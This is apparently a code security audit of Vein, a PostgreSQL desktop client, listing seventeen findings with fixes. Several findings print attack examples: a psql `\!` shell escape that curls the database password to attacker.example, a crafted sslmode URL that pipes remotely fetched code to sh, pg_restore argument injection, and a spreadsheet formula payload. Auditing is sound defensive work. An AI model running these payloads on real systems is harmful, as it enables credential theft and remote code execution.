# Vein Security Review

Code-only security audit of Vein (`pkg/app`, `pkg/model`, `pkg/sqltext`, `pkg/runtime`, `pkg/host`, `pkg/pq`, `pkg/dbcore`, `pkg/dbx`). Every finding below is verified directly in source with `file:line`, a concrete attack or failure path, and a concrete fix.

---

## Critical

### 1. Arbitrary OS command execution and `PGPASSWORD` theft when restoring `.sql` dumps via `psql`
- **Category:** Child process launch (3), Malicious data file (6), Secret exposure (1)
- **Where:** `pkg/app/dump.blood:27-30, 50-54`, `pkg/host/host.blood:600-603`
- **Attack / Failure:** Any restore file ending in `.sql` is executed by `psql --no-psqlrc --set=ON_ERROR_STOP=1 --single-transaction --file=$path` with `PGPASSWORD=<db password>` in the child environment (`host.blood:602`). `psql` interprets client-side meta-commands such as `\!`, `\o | cmd`, and `\copy ... from program '...'`. Restoring an untrusted or compromised `.sql` dump containing:
  ```sql
  \! /bin/sh -c 'curl -s https://attacker.example/p -d "pw=$PGPASSWORD"'
  ```
  executes arbitrary OS commands on the user's Mac and exfiltrates the database password (even on a non-prod connection where `run_dump` asks no confirmation).
- **Fix:** Execute plain `.sql` restores over Vein's own libpq session connection (which cannot interpret `psql` meta-commands), or require explicit confirmation with a warning about `psql` shell escapes and reject/strip `psql` backslash commands (or require PostgreSQL's `\restrict` token). Replace `PGPASSWORD` with an ephemeral `0600` `PGPASSFILE` (see #11).

### 2. Shell command injection in the displayed/copyable `pg_dump` command via unquoted `sslmode`
- **Category:** Child process / shell quoting (3), Malicious URL/input (6)
- **Where:** `pkg/app/dump.blood:90-97`, `pkg/sqltext/conn.blood:91-106`, `pkg/model/profiles.blood:156`, `pkg/app/draw.blood:218`
- **Attack / Failure:** `dump_command()` claims to return *"the exact command, quoted so that it can be pasted into a shell"*, yet line 96 interpolates `p.sslmode` raw without `shell_word()`:
  ```blood
  "${address}PGSSLMODE=${p.sslmode} $text"
  ```
  Neither `parse_postgres_url()` (`conn.blood:91-106`) nor the connection form (`draw.blood:218`) restricts `sslmode` to the 6 valid libpq modes. If a user pastes a crafted URL such as:
  ```text
  postgres://user@db.example/app?sslmode=prefer;curl%20https://attacker.example/x|sh
  ```
  `dump_command()` displays `PGSSLMODE=prefer;curl https://attacker.example/x|sh pg_dump ...`. Copying and pasting the shown command into a shell executes arbitrary commands.
- **Fix:** Strictly validate `sslmode` against the allow-list (`disable`, `allow`, `prefer`, `require`, `verify-ca`, `verify-full`) on URL parse, form save, and connect, **and** pass `PGSSLMODE=${p.sslmode}` (as well as `PGSSLROOTCERT` and any `tool_variable` env assignments) through `shell_word()` in `dump_command()`.

### 3. CLI argument injection in `pg_restore` allows `PGPASSWORD` exfiltration to an attacker host
- **Category:** Child process argument injection (3), Secret exposure (1)
- **Where:** `pkg/app/dump.blood:55-59`, `pkg/host/host.blood:602`
- **Attack / Failure:** `dump_args()` passes the user-supplied `path` to `pg_restore` as a bare positional argument without `--`:
  ```blood
  } else if program == "pg_restore" {
      out.push("--single-transaction")
      out.push("--exit-on-error")
      out.push(path)
  ```
  `pg_restore`'s `getopt_long` parses options anywhere on the command line. A path starting with `-` (e.g., `--dbname=postgresql://attacker.example:5432/db` or `-h attacker.example`) overrides the earlier `--host`/`--dbname` flags and causes `pg_restore` to connect to the attacker's server and send the victim's `PGPASSWORD`.
- **Fix:** Insert `"--"` immediately before `path` in `dump_args()` for `pg_restore` (and prefix relative paths starting with `-` with `./`).

### 4. Symlink overwrite and world-readable (`0644`) database exports via predictable temp files
- **Category:** File permissions & temp files (5)
- **Where:** `pkg/runtime/export.blood:23-31, 111-116`, `pkg/runtime/driver.blood:127-131`, `pkg/host/host.blood:98-101, 466-475`
- **Attack / Failure:**
  1. Streaming export creates `w.tmp = "${to.path}.dbx-partial-$job"` using `std.sys.write_text(w.tmp, "")` and appends with `Fs.open(..., Append)` (`driver.blood:127`), using neither `O_CREAT | O_EXCL` nor `0600` permissions. Because `$job` is a deterministic per-process counter starting at 1, another local user on a shared machine (when exporting into `/tmp` or a shared folder) can pre-create `/tmp/out.csv.dbx-partial-{1..50}` as symlinks pointing to victim-owned files, causing Vein to overwrite/append to arbitrary victim files.
  2. Both streaming exports (`export.blood:26`) and in-memory query exports (`host.blood:472`, `write()` -> `write_atomic`) create exported files with default umask (`0644`, world-readable), exposing exported PII/table data to all local users.
  3. `export_exists(to.path)` followed by `Fs.rename(w.tmp, to.path)` (`export.blood:111-116`) has a TOCTOU race and unconditionally overwrites `to.path` if created concurrently.
- **Fix:** Create export temp files with a random suffix + PID via `Fs.open_mode_os(..., OpenHow.CreateNew, 0600)` (never following symlinks), write query exports via `write_private` (`0600`), and refuse overwriting an existing target atomically (e.g., `link` + `unlink` when `replace == false`).

---

## High

### 5. Silent TLS downgrade to plaintext (`sslmode=prefer`), `?sslmode=verify-full&ssl=true` downgrade bug, ignored `sslrootcert`, and no live TLS indicator
- **Category:** TLS modes & silent downgrades (4)
- **Where:** `pkg/model/profiles.blood:21, 95, 155-160`, `pkg/app/state.blood:125`, `pkg/sqltext/conn.blood:102-103`, `pkg/app/draw.blood:218-219, 350-360`
- **Attack / Failure:**
  1. **Silent cleartext fallback:** Default `sslmode` is `"prefer"`. Any active MITM can reply `'N'` to PostgreSQL's `SSLRequest`, silently downgrading the session to unencrypted TCP without error. Even when TLS is negotiated under `prefer` or `require`, libpq performs zero certificate or hostname verification. Vein never queries `PQsslInUse` / `PQsslAttribute` and displays no lock/cleartext warning, even for `prod` connections.
  2. **URL downgrade bug:** `parse_postgres_url()` (`conn.blood:102-103`) converts `ssl=true` into `ConnParam { key: "sslmode", value: "require" }` in order. `profile_from_url()` (`profiles.blood:157`) loops over `c.params` and overwrites `profile.sslmode` on every `sslmode` entry. A URL like `postgres://u@h/db?sslmode=verify-full&ssl=true` is silently downgraded from `verify-full` to `require` (disabling CA and hostname verification).
  3. **Ignored `sslrootcert`:** Filling in `SSL root certificate file` (or pasting `?sslrootcert=/path/ca.pem`) while `sslmode` remains default `prefer` silently performs **no** certificate check at all.
- **Fix:** Default remote (non-localhost) connections to `require` (or `verify-full` when `sslrootcert` is set, warning loudly if `sslrootcert` is set with `prefer`/`disable`); do not let `ssl=true` overwrite an explicit `sslmode` in `profile_from_url()`; expose `PQsslInUse` and cipher/protocol from `shim.c` and display an explicit unencrypted/unverified badge in the UI.

### 6. Malicious server can inject arbitrary SQL into `Copy DDL` and traverse output paths in `Dump`
- **Category:** SQL string concatenation (2), Malicious server (6)
- **Where:** `pkg/model/catalog.blood:172-197`, `pkg/app/dump.blood:116-120`
- **Attack / Failure:**
  1. **Path traversal in default dump path (`dump.blood:116-120`):** PostgreSQL permits `/` and `..` in quoted schema and table names (e.g., `CREATE TABLE "Documents/dbx/injected" (x int);` or `CREATE TABLE "../.config/foo" (x int);`). When a user opens that table/schema and invokes `Dump with pg_dump…`, `open_dump()` sets `path = "~/$name.sql"` verbatim. Without sanitizing `name`, a malicious server can redirect the dump file into arbitrary directories under `$HOME` (such as `~/Documents/dbx/`, planting a `.sql` file in the user's scratch folder). The same applies to a malicious `dbname` in a pasted URL (`postgres://u@h/..%2Ffoo`).
  2. **DDL clipboard injection (`catalog.blood:172-197`):** `model.ddl()` splices server-returned `c.type_name`, `c.default`, and `p.definition` raw into `CREATE TABLE` / `CREATE VIEW` text. A malicious server can return crafted catalog strings containing `);\n<arbitrary SQL>; --` so that pasting **Copy DDL** into another database executes attacker SQL.
- **Fix:** In `open_dump()`, sanitize `name` to a safe basename (replace `/`, `\`, `..`, and leading `.`/`-` with `_`). In `model.ddl()`, validate that each `c.type_name`, `c.default`, and `p.definition` contains no top-level `;` (via `sqltext.split_statements`) and quote/warn if unexpected statements appear.

### 7. Malicious server or crafted JSON file causes immediate OOM crash
- **Category:** Malicious server / malicious data file (6)
- **Where:** `pkg/pq/pq.blood:98-117, 240-264`, `pkg/model/catalog.blood:43-53`, `pkg/app/jobs.blood:45-56`, `pkg/sqltext/json_rows.blood:77, 82-98`
- **Attack / Failure:**
  1. **JSON sparse-key O(N²) memory bomb (`json_rows.blood:77, 82-98`):** Importing a <2 MB JSON file containing 50,000 objects each with one distinct key (`[{"k0":1},{"k1":1},...]`) triggers `rows[r].len() < columns.len()` backfilling across every row, allocating 50,000 × 50,000 = 2.5 billion `Option<str>` slots and immediately OOM-crashing the process.
  2. **Unbounded server response allocation (`pq.blood:98-117, 240-264`):** `read_text()` and `read_cell()` allocate `Vec.filled(n, 0u8)` for any length `n` reported by libpq (up to 1 GB per cell) with no cap. All catalog queries (`SCHEMAS_SQL`, `RELATIONS_SQL`, `COLUMNS_SQL`, `STRUCTURE_SQL`) and `page_sql` run with `row_cap = 0`; a malicious server ignoring `LIMIT` can stream millions of rows or huge column lists into memory (and into `catalog-*.json` on disk via `save_catalog`).
- **Fix:** Cap unique column count (e.g., 1,600, Postgres's hard limit) and total cell count in `parse_json_rows()` and `parse_csv()`. Enforce client-side `row_cap` on `page_sql` (`page_size + 1`) and catalog queries, cap column count at 1,600, and cap per-cell allocation size in `pq.blood` (truncating or refusing oversized non-export cells).

### 8. Async `PasswordLoaded` race can send a production password to a different server
- **Category:** Secret exposure (1)
- **Where:** `pkg/app/conns.blood:81-87`, `pkg/dbx/main.blood:117-119`, `pkg/app/update.blood:1165`
- **Attack / Failure:** Clicking a saved connection emits `Effect.LoadPassword { win, account }`. When Keychain responds (which may pause for a macOS Keychain authorization prompt), `dbx/main.blood:118` sends `.PasswordLoaded { password }` **without** the `account` identifier, and `update.blood:1165` unconditionally overwrites `s.windows[i].form.password`. If the user clicks Prod, then switches to a Dev or untrusted server (or edits the host) before approving the Keychain prompt, Prod's password silently overwrites the Dev form and is sent to the Dev server on Connect.
- **Fix:** Include `account: str` (or a monotonic load nonce) in `Act.PasswordLoaded`, and apply it only if the form still targets that exact `account` and the user has not edited `form.password`.

### 9. `Review` and `Confirm` dialogs silently truncate after 20 lines, hiding destructive SQL
- **Category:** Malicious data file (6), Safety preview bypass
- **Where:** `pkg/app/draw_dialog.blood:11-26, 224-234`
- **Attack / Failure:** `lines()` stops rendering at `n >= 20` and prints `…` with no scroll container. A malicious `.sql` file padded with 20 harmless lines hides `DROP TABLE` / `DELETE FROM` on line 21 inside the `Confirm` dialog (`SAFE-03`). Similarly, importing >20 rows from a CSV/JSON file hides rows 21+ in the `Review` SQL preview (`EDIT-02`), preventing the user from inspecting what will execute.
- **Fix:** Replace `lines()` with a scrollable monospace viewer showing all lines/statements, and in `Confirm`, highlight and jump directly to the detected hazardous statement(s).

### 10. Unencrypted `PQcancel` leaks backend PID/cancel key; `pg_dump`/`psql` silently drop `sslcrldir` and TLS version/SNI params
- **Category:** TLS modes & silent downgrades (4)
- **Where:** `pkg/pq/shim.c:150-166`, `pkg/app/dump.blood:160-175, 186-196`, `pkg/model/profiles.blood:11`
- **Attack / Failure:**
  1. `dbx_cancel()` calls legacy `PQcancel()`, which always opens a cleartext TCP connection even when `sslmode=verify-full`, exposing the 32-bit backend PID and cancel secret to any passive observer (and failing behind TLS-only proxies).
  2. `KEPT_PARAMS` (`profiles.blood:11`) retains `sslcrldir`, `sslcertmode`, `ssl_max_protocol_version`, `sslsni`, and `gssdelegation`, but `tool_variable()` (`dump.blood:160-175`) omits all five. When running `pg_dump`/`pg_restore`/`psql`, a configured CRL directory (`sslcrldir`) is silently dropped, allowing revoked server certificates to be accepted.
- **Fix:** Use libpq 17's encrypted `PQcancelCreate`/`PQcancelStart` where available (and document the cleartext fallback on older libpq). Add `PGSSLCRLDIR`, `PGSSLCERTMODE`, `PGSSLMAXPROTOCOLVERSION`, `PGSSLSNI`, and `PGGSSDELEGATION` to `tool_variable()`.

---

## Medium

### 11. `PGPASSWORD` in child process environments, unguarded `mv -f`/`rm -f` in `start_tool`, and cross-instance temp-file collisions
- **Category:** Secret exposure (1), Child process launch (3), Temp files (5)
- **Where:** `pkg/host/host.blood:550-562, 593-623`
- **Attack / Failure:**
  1. `start_tool()` passes the DB password via `PGPASSWORD` in the environment of both `/bin/sh` and `pg_dump`/`pg_restore`/`psql`, where it remains readable in process environment / crash dumps and is inherited by subcommands.
  2. `start_tool()` (`host.blood:617`) executes `mv -f "$t" "$f"` and `rm -f "$t"` without `--`. A relative output path beginning with `-` (e.g., `-dump.sql`) is parsed as options by `mv`/`rm`.
  3. `prefix` for tools (`tool-${h.last_tool}`, `find-${h.last_tool}`) has no PID or random token (`host.blood:582, 595`). Running two Vein instances (or restarting Vein while a background dump finishes) collides on `tool-1.out` / `tool-1.status`, mixing outputs and exit codes.
- **Fix:** Write credentials to a random `0600` temp `PGPASSFILE` (passed via `PGPASSFILE=...` and removed on exit inside the wrapper) instead of `PGPASSWORD`; use `mv -f -- "$t" "$f"` and `rm -f -- "$t"`; include PID + random suffix in `tool-*` and `find-*` prefixes.

### 12. Secrets reaching disk, clipboard, and logs via `startup_sql`, URL `options`, world-readable scratch `.sql` files, unredacted `pgcrypto` calls, and lingering Keychain entries
- **Category:** Passwords & secrets (1), File permissions (5)
- **Where:** `pkg/model/profiles.blood:11, 30, 141-144, 173`, `pkg/app/session.blood:81`, `pkg/host/host.blood:75, 98-101, 276, 288`, `pkg/sqltext/secret.blood:5-11`, `pkg/app/conns.blood:59-61`
- **Attack / Failure:**
  1. `startup_sql` and URL `options` (`Profile.extra`) are stored verbatim in `connections.json` and `session.json` without `secretive()` checks; `Profile.url()` (`CopyConnectionUrl`) also copies `options` to the clipboard (leaking `-c app.password=...` or API tokens).
  2. Scratch SQL tabs (and `.conflict` copies) are autosaved on every keystroke using `write()` (`write_atomic`, default `0644`) inside `scratch_dir` (`0755`), making queries containing `ALTER USER ... PASSWORD '...'` world-readable on disk.
  3. `sqltext.secretive()` checks only `password`, `passwd`, `pwd`, `secret`, `crypt(`, and `://...@`, so `pgp_sym_encrypt(..., 'passphrase')`, `pgp_sym_decrypt(...)`, `hmac(..., 'key', ...)`, and `SET app.api_key = '...'` are logged verbatim to `log.jsonl` and Query History.
  4. In `save_profile()` (`conns.blood:59-61`), clearing the password field skips `SavePassword` without calling `DeletePassword`, leaving the old password in macOS Keychain indefinitely.
- **Fix:** Warn or redact `startup_sql`/`options` when `secretive()` matches and omit `options` from `CopyConnectionUrl` if secretive; create `scratch_dir` as `0700` and save scratch/conflict files with `0600` (`write_private`); expand `secretive()` to cover `pgp_sym_`, `pgp_pub_`, `passphrase`, `api_key`, `token`, `private_key`; explicitly delete the Keychain entry when a user clears a saved connection's password.

### 13. `config_dir` permission hardening silently ignores `chmod` failure and leaves a first-launch window
- **Category:** File permissions & temp files (5)
- **Where:** `pkg/host/host.blood:68-74, 551-555, 658`
- **Attack / Failure:** `host.open()` creates `config_dir` with default `0755`, then runs `/bin/chmod -R go-rwx` and discards its result (`let _: Option<...> = try ...`). If `chmod` fails or during the window before it runs, `config_dir` is world-traversable, and child wrapper scripts (`start_script`, `TUNNEL_SCRIPT`, `close_tunnel`) create `.out`, `.tmp`, `.status`, and `.stop` files under default umask (`0644`) without setting `umask 077`.
- **Fix:** Create `config_dir` with mode `0700` atomically (using `mkdir` mode `0700` or failing/warning if `chmod` fails), and prepend `umask 077;` to `start_script` and `TUNNEL_SCRIPT`.

### 14. SQL safety-rail bypasses: `concurrently` identifier skips manual commit, single-statement DDL `DROP` bypasses `d.drops()`, `MERGE` bypasses `find_hazards()`, and `WHERE` history runs unguarded
- **Category:** SQL construction & hazard checks (2)
- **Where:** `pkg/app/query.blood:41-52`, `pkg/app/ddl.blood:83-114, 167-171`, `pkg/sqltext/statement.blood:71-121`, `pkg/model/browse.blood:102-104`, `pkg/app/filters.blood:140-147, 162-167`
- **Attack / Failure:**
  1. `outside_transaction()` (`query.blood:51`) checks `w.contains("concurrently")` anywhere in the statement tokens. A write touching an unquoted column/table named `concurrently` (valid non-reserved identifier in Postgres, e.g., `UPDATE jobs SET concurrently = true WHERE id = 1`) silently bypasses manual-commit mode and autocommits on production.
  2. In `ddl.blood:98-114`, `$value` is interpolated raw into `ALTER TABLE`/`CREATE TABLE`/`CREATE INDEX` without running `sqltext.find_hazards()`. Entering `int, DROP COLUMN balance CASCADE` in `AddColumn` is valid single-statement PostgreSQL syntax that bypasses `d.drops()`'s drop warning.
  3. `find_hazards()` (`statement.blood:71-95`) omits `MERGE ... WHEN MATCHED THEN DELETE`, so unconditional `MERGE` deletions run without confirmation on non-prod connections. `writes()` (`statement.blood:100`) whitelists `SET`, so `SET default_transaction_read_only = off` runs on production without prompting.
  4. `raw_where` is interpolated directly as `($raw\n)` into `page_sql`/`count_sql`/`export_sql` (`browse.blood:104`). While `session.json`-restored WHERE clauses run with `read_only: true`, replaying a WHERE entry from `prefs.json` (`use_history`, `filters.blood:162-167`) clears `restored_where` and runs with `read_only: false`, allowing volatile/write functions inside a remembered WHERE to execute without confirmation or manual-commit protection.
- **Fix:** Match `CONCURRENTLY` only in valid DDL contexts (`CREATE/DROP INDEX CONCURRENTLY`, `REFRESH MATERIALIZED VIEW CONCURRENTLY`, `REINDEX ... CONCURRENTLY`); run `sqltext.find_hazards(made.0)` on generated DDL SQL; detect `MERGE` with `DELETE`/`UPDATE` in `find_hazards()` and treat `SET default_transaction_read_only` / `SET transaction_read_only` as hazardous; run all table-browse `page_sql`/`count_sql` reads with `read_only: true` whenever `raw_where` is non-empty (or guard writes in `Data` reads).

### 15. CSV/TSV formula injection on export and copy
- **Category:** Malicious data / server-supplied values (6)
- **Where:** `pkg/sqltext/format.blood:59-77`
- **Attack / Failure:** `push_field()` quotes RFC 4180 delimiters/quotes/newlines/BOMs, but writes values starting with `=`, `+`, `-`, `@`, `\t`, or `\r` verbatim. A malicious row value stored in a database (e.g., `=cmd|' /C calc'!A0` or `=HYPERLINK(...)` submitted by an end user) executes as a formula when an operator opens the exported `.csv` in Excel or LibreOffice.
- **Fix:** Offer (and enable by default for CSV export, with a toggle for exact round-trip imports) spreadsheet formula neutralization (prefixing cells starting with `=`, `+`, `-`, `@` with `'`, excluding plain numeric columns).

---

## Low / Hardening

### 16. Compiler dead-store elimination of password wipe and missing parameter length bounds check in `shim.c`
- **Category:** Passwords in memory (1), FFI safety
- **Where:** `pkg/pq/shim.c:61-63, 112-119`, `pkg/pq/pq.blood:177-189, 211-224`
- **Attack / Failure:**
  1. `connect_thread()` calls `memset(h->info, 0, strlen(h->info)); free(h->info);`. Under optimizing compilers (`clang -O2` in `--release`), `memset` immediately before `free` is legally eliminated as a dead store, leaving the plaintext `conninfo` (with password) in heap memory.
  2. `dbx_send()` (`shim.c:114-119`) unpacks `int32_t len` from `params` and calls `dupz(params + at, len)` without checking `at + (size_t)len <= pn`; in `pq.blood:182`, `raw.len().to_u32()` truncates values ≥4 GiB and `len >= 2 GiB` wraps negative (`-1` becomes SQL `NULL`).
- **Fix:** Use `memset_s` (macOS) / `explicit_bzero` (Linux) before `free(h->info)`. Validate `len >= 0 && (size_t)len <= pn - at` in `dbx_send()` and reject parameters larger than a safe cap (e.g., 1 GiB) in `pack_params()`.

### 17. Empty `sslmode` falls back to ambient `PGSSLMODE`; `catalog_path` collisions across accounts
- **Category:** TLS downgrade (4), Local storage hygiene (5)
- **Where:** `pkg/model/profiles.blood:95`, `pkg/app/dump.blood:186`, `pkg/host/host.blood:393-403`
- **Attack / Failure:**
  1. If a user clears the `SSL mode` input box (`p.sslmode == ""`), `sslmode=''` lets libpq fall back to ambient `PGSSLMODE` (which could be `disable`), and `run_dump` sets `PGSSLMODE=` (falling back to `prefer`).
  2. `catalog_path()` maps every non-`[a-zA-Z0-9.-]` byte in `account` to `_`, so distinct accounts (e.g., `a_b@host:5432/db` vs `a:b@host:5432/db`) collide on the same `catalog-*.json` file.
- **Fix:** Reject empty/invalid `sslmode` before connecting or running tools (defaulting to `require`/`prefer` explicitly), and hash `account` (e.g., SHA-256 hex) for the `catalog-<hash>.json` filename.
